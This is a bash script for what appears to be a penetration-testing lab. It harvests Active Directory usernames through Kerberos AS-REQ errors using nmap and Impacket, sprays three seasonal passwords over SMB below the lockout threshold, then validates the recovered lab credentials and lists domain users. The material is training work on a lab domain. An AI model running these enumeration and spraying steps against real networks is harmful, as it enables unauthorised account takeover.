#!/usr/bin/env bash
# Lab 02 - Kerberos username harvesting + a small seasonal-password spray.
#
# Playbook: section 3 (initial access) and section 4 (enumeration).
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=../_lib.sh
source "$(dirname "$HERE")/_lib.sh"

LAB_ID="02"
LAB_SLUG="username-harvest-and-spray"
LAB_TITLE="Kerberos username harvesting and seasonal-password spray"
LAB_SECTIONS="3,4"
evidence_init "$HERE/evidence"
require_lab

USERS="$ROOT/wordlists/users.txt"
# Three attempts per account at most. The lab lockout threshold is five.
SPRAY_PASSWORDS=('Spring2026!' 'Support2026!' 'Winter2026!')

{
  banner "2.1 Username harvesting via the Kerberos AS-REQ error oracle (nmap)"
  echo "[*] wordlist: $USERS ($(grep -cv '^#' "$USERS") names)"
  if have nmap; then
    nmap -Pn -p 88 --script krb5-enum-users \
      --script-args "krb5-enum-users.realm=${REALM},userdb=${USERS}" \
      --host-timeout 180s "$DC_IP" 2>&1
  else
    echo "nmap not installed - see the Impacket fallback below"
  fi
} 2>&1 | tee "$EVIDENCE/01-nmap-userenum.txt"

# Deterministic normalisation: use Impacket's AS-REQ oracle as well, so the
# valid-user list does not depend on nmap's output format.
{
  banner "2.2 Username harvesting with Impacket (normalised output)"
  "$PYTHON" "$ROOT/tools/kerb_userenum.py" \
    --dc "$DC_IP" --domain "$REALM" --users-file "$USERS" \
    --valid-out "$EVIDENCE/02-valid-users.txt"
} 2>&1 | tee "$EVIDENCE/02-impacket-userenum.txt"

VALID_COUNT=$(grep -c . "$EVIDENCE/02-valid-users.txt" 2>/dev/null || echo 0)
echo "[*] valid accounts discovered: $VALID_COUNT"
if [ "$VALID_COUNT" -ge 6 ]; then
  check_pass "Accounts enumerated without credentials" "${VALID_COUNT} valid sAMAccountNames"
else
  check_fail "Accounts enumerated without credentials" "only ${VALID_COUNT} accounts found"
fi
if grep -qi "j.smith" "$EVIDENCE/02-valid-users.txt"; then
  check_pass "Enumeration identifies a real analyst account" "j.smith confirmed via AS-REQ oracle"
fi
if grep -qiE "Discovered|j\\.smith" "$EVIDENCE/01-nmap-userenum.txt"; then
  check_pass "nmap krb5-enum-users agrees" "independent tool confirms the account list"
fi

{
  banner "2.3 Seasonal-password spray (three attempts per account)"
  echo "[*] Lockout policy: 5 attempts / 15 minutes - three attempts cannot lock an account"
  : > "$EVIDENCE/03-spray.txt"
} 2>&1 | tee -a "$EVIDENCE/03-spray.txt"

SPRAY_HITS="$EVIDENCE/03-spray-valid.txt"
: > "$SPRAY_HITS"
for password in "${SPRAY_PASSWORDS[@]}"; do
  {
    step "password: $password"
    "$PYTHON" "$ROOT/tools/spray_smb.py" \
      --host "$DC_IP" --domain "$DOMAIN" \
      --users-file "$EVIDENCE/02-valid-users.txt" \
      --password "$password" --delay 0.15 \
      --json-out "$EVIDENCE/03-spray-$(echo "$password" | tr -cd 'A-Za-z0-9').json" || true
  } 2>&1 | tee -a "$EVIDENCE/03-spray.txt"

  # Collect the accounts that accepted this password.
  "$PYTHON" - "$EVIDENCE" "$password" >> "$SPRAY_HITS" <<'PY' || true
import glob, json, os, sys
ev, password = sys.argv[1], sys.argv[2]
for path in glob.glob(os.path.join(ev, "03-spray-*.json")):
    try:
        with open(path, encoding="utf-8") as fh:
            data = json.load(fh)
    except (OSError, ValueError):
        continue
    if data.get("password") != password:
        continue
    for user in data.get("valid", []):
        print(f"{user}\t{password}")
PY
done

sort -u "$SPRAY_HITS" -o "$SPRAY_HITS"
echo
echo "[*] valid spray hits:"
cat "$SPRAY_HITS"

if awk -F'\t' '$1=="j.smith"' "$SPRAY_HITS" | grep -q .; then
  check_pass "Spray finds the finance analyst password" "j.smith:Spring2026! (1 attempt)"
else
  check_fail "Spray finds the finance analyst password" "j.smith did not accept a sprayed password"
fi
if awk -F'\t' '$1=="hd.support"' "$SPRAY_HITS" | grep -q .; then
  check_pass "Spray finds the helpdesk account password" "hd.support:Support2026! (1 attempt) - Tier-1 foothold"
else
  check_fail "Spray finds the helpdesk account password" "hd.support did not accept a sprayed password"
fi

{
  banner "2.4 Credential validation and identity of the compromised accounts"
  "$PYTHON" "$ROOT/tools/smb_credcheck.py" \
    --host "$DC_IP" --domain "$DOMAIN" --user j.smith --password 'Spring2026!' || true
  echo
  "$PYTHON" "$ROOT/tools/ad_whoami.py" \
    --host "$DC_IP" --domain "$DOMAIN" --user j.smith --password 'Spring2026!' \
    --base "$BASE_DN" --json-out "$EVIDENCE/04-j.smith-whoami.json" || true
  echo
  "$PYTHON" "$ROOT/tools/smb_credcheck.py" \
    --host "$DC_IP" --domain "$DOMAIN" --user hd.support --password 'Support2026!' || true
  echo
  "$PYTHON" "$ROOT/tools/ad_whoami.py" \
    --host "$DC_IP" --domain "$DOMAIN" --user hd.support --password 'Support2026!' \
    --base "$BASE_DN" --json-out "$EVIDENCE/05-hd.support-whoami.json" || true
  echo
  imp GetADUsers "$REALM/j.smith:Spring2026!" -dc-ip "$DC_IP" -all 2>&1 | head -n 20 || true
} 2>&1 | tee "$EVIDENCE/04-credential-validation.txt"

if grep -q "j.smith -> valid" "$EVIDENCE/04-credential-validation.txt" 2>/dev/null && \
   grep -q "hd.support -> valid" "$EVIDENCE/04-credential-validation.txt" 2>/dev/null; then
  check_pass "Discovered credentials authenticate" "j.smith and hd.support accepted by SMB"
else
  check_fail "Discovered credentials authenticate" "credential checks did not both succeed"
fi

finish_lab "Enumerated valid accounts through Kerberos AS-REQ errors and recovered two weak passwords with three spray attempts."
